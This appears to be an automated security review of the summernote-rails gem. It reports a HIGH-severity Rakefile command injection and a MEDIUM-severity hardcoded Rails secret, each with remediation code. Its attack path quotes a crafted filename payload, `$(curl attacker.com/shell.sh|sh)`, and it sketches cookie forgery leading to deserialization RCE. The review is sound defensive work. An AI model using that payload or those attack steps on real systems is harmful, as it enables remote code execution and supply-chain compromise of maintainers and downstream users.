# Security Review — antoniobg/summernote-rails

**Date:** 2026-05-11  
**Scan type:** Scheduled at-rest codebase review  
**Branch:** `cursor/codebase-security-review-2a9f`

---

## Summary

| Severity | Count |
|----------|-------|
| High     | 1     |
| Medium   | 1     |

---

## Finding 1: Supply-Chain Command Injection in Rakefile (HIGH)

**Location:** `Rakefile:38-43` (primary), `Rakefile:6,11` (secondary vector)

**Description:**  
The `Rakefile` `update` task downloads a release zip from the upstream summernote GitHub repository, extracts it, and copies assets into the vendor directory. Filenames from the extracted zip are interpolated directly into Ruby backtick shell commands without any sanitization or escaping. An attacker who compromises the upstream `summernote/summernote` repository can publish a release containing files with shell metacharacters in their names, achieving arbitrary command execution on the maintainer's machine when they run `rake update`.

A secondary vector exists on lines 6 and 11 where `Kernel#open` is used with a URL obtained from the GitHub API JSON response. In Ruby 2.x with `open-uri` loaded, if the `browser_download_url` field starts with `|`, `Kernel#open` interprets it as a pipe command and executes it.

**Impact:**  
Remote code execution on the gem maintainer's development machine. If the maintainer's machine is compromised, the attacker can backdoor the gem's vendored JavaScript assets before publication to RubyGems, compromising all downstream Rails applications that depend on `summernote-rails`. This is a full supply-chain attack vector.

**Attack Path:**
1. Attacker compromises the upstream `summernote/summernote` GitHub repository (or gains release publishing access)
2. Attacker publishes a new release with a zip containing files with crafted names, e.g., `test$(curl attacker.com/shell.sh|sh)` in the `dist/plugin/` directory
3. Gem maintainer runs `rake update` to sync to the latest upstream release
4. `download_release_file` downloads and extracts the malicious zip to `tmp/`
5. `copy_assets` iterates over `Dir["tmp/dist/plugin/*"]`, picking up the malicious filename
6. Line 39: `` `cp -R #{file}/ vendor/assets/...` `` interpolates the filename into a backtick shell command
7. The shell evaluates `$(curl attacker.com/shell.sh|sh)` as a subshell, executing arbitrary commands
8. Attacker gains RCE on the maintainer's machine and can inject backdoors into vendored assets

**Evidence:**
- `Rakefile:38-39` — Unsanitized `#{file}` interpolated into backtick shell command
- `Rakefile:42-43` — Same pattern with language files
- `Rakefile:6` — `open(url)` uses `Kernel#open` which supports pipe execution
- `Rakefile:11` — `open(zip_url, "rb")` with attacker-controlled `zip_url`

**Remediation:**  
Replace backtick shell commands with `FileUtils` methods that don't invoke a shell:

```ruby
def copy_assets
  clean_assets

  FileUtils.cp("tmp/dist/summernote.js", "vendor/assets/javascripts/summernote/summernote.js")
  FileUtils.cp("tmp/dist/summernote.css", "vendor/assets/stylesheets/summernote.css")
  FileUtils.cp_r(Dir["tmp/dist/font/*"], "vendor/assets/fonts")

  Dir["tmp/dist/plugin/*"].each do |file|
    FileUtils.cp_r(file, "vendor/assets/javascripts/summernote/plugin/#{File.basename(file)}")
  end

  Dir["tmp/dist/lang/*"].each do |file|
    dest_name = File.basename(file).gsub('summernote-', '')
    FileUtils.cp(file, "vendor/assets/javascripts/summernote/locales/#{dest_name}")
  end
end
```

For the URL fetching, replace `open()` with `URI.open()` (Ruby 2.7+) or use `Net::HTTP` / `Down` gem to avoid `Kernel#open` pipe injection:

```ruby
require 'net/http'
require 'uri'

def download_release_file
  url = URI('https://api.github.com/repos/summernote/summernote/releases/latest')
  response = Net::HTTP.get(url)
  zip_url = URI(JSON.parse(response)['assets'].first['browser_download_url'])

  # Validate URL scheme
  raise "Unexpected URL scheme: #{zip_url.scheme}" unless %w[http https].include?(zip_url.scheme)

  FileUtils.rm_rf("tmp")
  FileUtils.mkdir_p("tmp")

  Net::HTTP.start(zip_url.host, zip_url.port, use_ssl: zip_url.scheme == 'https') do |http|
    resp = http.get(zip_url.request_uri)
    File.open("tmp/summernote.zip", "wb") { |f| f.write(resp.body) }
  end
end
```

**PoC Video Notes:** A PoC video is not feasible without modifying an upstream repository. The vulnerability can be verified by creating a zip with a shell metacharacter filename and running the `copy_assets` function against it.

---

## Finding 2: Hardcoded Secret Key Base in Example Application (MEDIUM)

**Location:** `example/config/secrets.yml:14,17`

**Description:**  
The example Rails application ships with hardcoded `secret_key_base` values for the development and test environments committed to the public repository. While production correctly reads from `ENV["SECRET_KEY_BASE"]`, anyone who clones and deploys the example application without changing these values exposes themselves to cookie forgery attacks.

**Impact:**  
An attacker who knows the `secret_key_base` can forge signed/encrypted Rails session cookies. On Rails 4.2.4 (the version used in the example Gemfile), this can lead to remote code execution via deserialization of crafted cookie payloads (a well-documented Rails attack vector). The blast radius is limited to deployments of the example app that haven't rotated the secret.

**Attack Path:**
1. Attacker clones the public repository and reads `secret_key_base` from `example/config/secrets.yml`
2. Target deploys the example app without changing the development/test secrets
3. Attacker crafts a signed session cookie using the known secret
4. For Rails 4.2.4, attacker can embed a serialized Ruby object payload in the cookie
5. Rails deserializes the payload, achieving remote code execution

**Evidence:**
- `example/config/secrets.yml:14` — Development secret: `789614369113e6...`
- `example/config/secrets.yml:17` — Test secret: `ba13338e9b320d...`
- `example/Gemfile:3` — Rails 4.2.4 (vulnerable to deserialization attacks with known secret)

**Remediation:**  
Remove hardcoded secrets from the committed file and use environment variables or `.env` files (gitignored) for all environments:

```yaml
development:
  secret_key_base: <%= ENV["SECRET_KEY_BASE"] %>

test:
  secret_key_base: <%= ENV["SECRET_KEY_BASE"] %>

production:
  secret_key_base: <%= ENV["SECRET_KEY_BASE"] %>
```

Add `example/config/secrets.yml` to `.gitignore` and provide a `secrets.yml.example` template instead.
